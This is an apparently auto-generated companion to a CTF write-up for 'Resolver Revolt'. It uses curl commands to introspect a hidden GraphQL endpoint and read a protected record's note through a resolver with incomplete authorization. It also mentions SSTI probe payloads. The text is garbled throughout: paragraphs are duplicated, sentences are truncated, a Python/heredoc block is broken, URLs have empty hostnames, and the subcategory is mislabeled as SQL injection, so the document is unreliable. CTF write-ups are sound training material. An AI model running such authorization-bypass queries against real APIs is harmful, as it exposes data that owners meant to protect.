# Resolver Revolt — Day 18 (Web Exploitation), played on the Day 25 release (2026-10-25)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1438E4E937284EB6`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-25/web-day-18-resolver-revolt.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-25/web-day-18-resolver-revolt.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Prompt (identical in all three modes): "Discover the schema and reach a resolver whose field-level control is incomplete. Vary the protocol surface without changing the underlying authorization discipline." What is delivered. Nothing downloadable. Web Exploitation challenges hand out *live targets*, not artifacts: each start response carries targets[], a list of {id, url} with a throwaway Cloudflare-fronted hostname (e.g. https://2da7c705….2026.huntress.ctf.games/ for our base variant). The base and Time Trial each have one target; the Mastery has four. There is no VPN and no Homebase step for these — they are reached directly over HTTPS. The targets for this write-up are long gone (instances are torn down on solve), so everything below is reconstructed from the saved request logs, not from re-contacting them. Questions and answer format. Every question is the same shape, one per target:

## Concept

Prompt (identical in all three modes): "Discover the schema and reach a resolver whose field-level control is incomplete. Vary the protocol surface without changing the underlying authorization discipline." What is delivered. Nothing downloadable. Web Exploitation challenges hand out *live targets*, not artifacts: each start response carries targets[], a list of {id, url} with a throwaway Cloudflare-fronted hostname (e.g. https://2da7c705….2026.huntress.ctf.games/ for our base variant). The base and Time Trial each have one target; the Mastery has four. There is no VPN and no Homebase step for these — they are reached directly over HTTPS. The targets for this write-up are long gone (instances are torn down on solve), so everything below is reconstructed from the saved request logs, not from re-contacting them. Questions and answer format. Every question is the same shape, one per target:

## Objective

Reproduce the documented solution for Resolver Revolt — Day 18 (Web Exploitation), played on the Day 25 release (2026-10-25) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2.1 Read the clue inventory
- 2.2 Find the GraphQL endpoint (it is the feature_route, and it is POST-only)
- 2.2 Find the GraphQL endpoint (it is the feature_route, and it is POST-only) (command 2)
- 2.2 Find the GraphQL endpoint (it is the feature_route, and it is POST-only) (command 3)

## Tools

curl, python, file, git

## Phases

### analysis: 2.1 Read the clue inventory

The landing page (GET /) is a "Graph Garden · GraphQL.js" training app whose hero button links to /api/clues. That endpoint is the map: Three facts fall out, all variant-specific: feature_route — the app's one interesting route. Its verb and hex suffix rotate per instance: we saw /inspect-46c9c6 (base), /submit-793208 (Time Trial), /action-f6d967 (Mastery Target 4). protected_reference — the id of the record whose data you are meant not to be able to read (16400 on base, 14902 on Mastery Target

```bash
curl -s https:///api/clues
# {"current_user":"analyst",
#  "feature_route":"/inspect-46c9c6",
#  "protected_reference":"16400",
#  "note":"The case index lists references; field access is checked by each resolver."}
```

### analysis: 2.2 Find the GraphQL endpoint (it is the feature_route, and it is POST-only)

The trap is that feature_route is the GraphQL endpoint, but it does not look like one and does not answer GET: It only responds to a POST GraphQL body. Introspection works, which gives the schema (the base proof_hunt log never POSTed, so no raw introspection response is saved in the attempt folder — the schema below is as the web agent recorded it live in notes-agent1.md): The schema is:

```bash
curl -s https:///inspect-46c9c6
# {"error":"not_found"}        /graphql
# {"error":"not_found"}        <- there is no /graphql
```

### analysis: 2.2 Find the GraphQL endpoint (it is the feature_route, and it is POST-only) (command 2)

The trap is that feature_route is the GraphQL endpoint, but it does not look like one and does not answer GET: It only responds to a POST GraphQL body. Introspection works, which gives the schema (the base proof_hunt log never POSTed, so no raw introspection response is saved in the attempt folder — the schema below is as the web agent recorded it live in notes-agent1.md): The schema is:

```bash
curl -s https:///inspect-46c9c6 \
  -H 'Content-Type: application/json' \
  --data '{"query":"{__schema{<REDACTED_FLAG><REDACTED_FLAG>}}}"}'
```

### analysis: 2.2 Find the GraphQL endpoint (it is the feature_route, and it is POST-only) (command 3)

The trap is that feature_route is the GraphQL endpoint, but it does not look like one and does not answer GET: It only responds to a POST GraphQL body. Introspection works, which gives the schema (the base proof_hunt log never POSTed, so no raw introspection response is saved in the attempt folder — the schema below is as the web agent recorded it live in notes-agent1.md): The schema is:

Documented artifact:
Query {
  caseIndex: [CaseReference!]!
  case(id): Case
}
Case          { id, title, note }
CaseReference { id, title, visibility }

### enumeration: 2.3 Enumerate references, then read the protected note

caseIndex lists references with a visibility. On the base variant it returned two — {8518, "workspace"} and {16400, "reference only"} (recorded by the agent in notes-agent1.md; the raw caseIndex response is not saved in the attempt). The "reference only" one is protected_reference — the index is allowed to *name* it, but you are not supposed to read its fields. The case(id) resolver is the one with incomplete field-level control: it happily returns the note field for the protected reference. One

```bash
curl -s https:///inspect-46c9c6 \
  -H 'Content-Type: application/json' \
  --data '{"query":"{case(id:\"16400\"){id title note}}"}'
# {"data":{"case":{"id":"16400","title":"…","note":"proof_"}}}
```

**Expected:** returned two — {8518, "workspace"} and {16400, "reference only"} (recorded by the agent in notes-agent1.

### analysis: 8. Reproduce offline

The live targets are gone (they return 410, and the task forbids contacting them), so "reproduce" here means replaying the saved evidence on a copy, never in place — tools/run.py (even --offline) rewrites files inside an attempt folder, so copy first. The reusable live path (for a future, still-up variant — do not run against these dead hosts) is a single command: Do not edit anything under the saved attempt folders (attempt.json/start.json, verdicts.jsonl, result.json, gaps.json, the web_l1/ lo

```bash
PY=~/huntress-ctf/.venv/bin/python
SRC=~/huntress-ctf/challenges/day-18/web-exploitation-day-18-resolver-revolt

# 1. Work on a copy, not the saved attempt.
cp -R "$SRC" /tmp/resolver-revolt && cd /tmp/resolver-revolt

# 2. The recon oracle the whole solve pivots on (saved verbatim for Mastery Target 4):
$PY -I -c "import json,base64; d=json.load(open('mastery/d18t4_clues.json')); print(base64.b64decode(d[0]['body']).decode())"
# -> {"current_user":"analyst","feature_route":"/action-f6d967","protected_reference":"14902","note":"…"}

# 3. See exactly what the shipped GET-only hunt did (and why it failed on the GraphQL target):
$PY -I -  no proof
          "mastery/web_l1/proof_hunt-proof-4.json"):    # mastery T4, GraphQL -> no proof
    d=json.load(open(f)); print("==",f,len(d),"requests")
    for r in d[:6]:
        body=base64.b64decode(r.get("body") or b"").decode("utf-8","replace")
        body=re.sub(r"proof_[0-9a-f]{32}","proof_",body).replace("\n"," ")
        print(" ", r["method"], r["status"], "/"+r["url"].split(".games/")[-1][:48], "=>", body[:80])
EOF

# 4. The three Mastery targets Layer 1 solved on its own (backup / idor / sqli).
#    Print only the values (route + shape), not seen's keys — the keys are the proof tokens.
$PY -I -c "import json; [print(l['answer_id'], l['shape'], list(l['seen'].values())) for l in map(json.loads, open('mastery/web_l1/proof_hunt.jsonl'))]"
```

**Expected:** return 410, and the task forbids contacting them), so "reproduce" here means replaying the saved evidence on a copy, never in place — tools/run.

### analysis: 8. Reproduce offline (command 2)

The live targets are gone (they return 410, and the task forbids contacting them), so "reproduce" here means replaying the saved evidence on a copy, never in place — tools/run.py (even --offline) rewrites files inside an attempt folder, so copy first. The reusable live path (for a future, still-up variant — do not run against these dead hosts) is a single command: Do not edit anything under the saved attempt folders (attempt.json/start.json, verdicts.jsonl, result.json, gaps.json, the web_l1/ lo

```bash
# $PY solvers/web/d25_graphql.py 
#   reads /api/clues, POSTs {case(id:""){id title note}} to feature_route,
#   prints the proof_ from data.case.note.
```

**Expected:** return 410, and the task forbids contacting them), so "reproduce" here means replaying the saved evidence on a copy, never in place — tools/run.

## Lessons Learned

- The GET-only hunt cannot do POST GraphQL authz. proof_hunt burned all its waves on the base, Time Trial
- Don't be fooled by the route name. The endpoint hides behind a feature-ish path and 404s on GET; that is not
- The day-25 look-ahead flagged this gap. docs/retro/day-25/predictions-web-exploitation.md (class row 5)
- A harmless recon bug worth cleaning. In …/mastery/d18t4_clues.json, the second recon request went to
- The SSTI payload spray proof_hunt threw at the feature_route (?q={{a*b}}, ?q=${a*b}, , Velocity

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-25/web-day-18-resolver-revolt.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-25/web-day-18-resolver-revolt.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
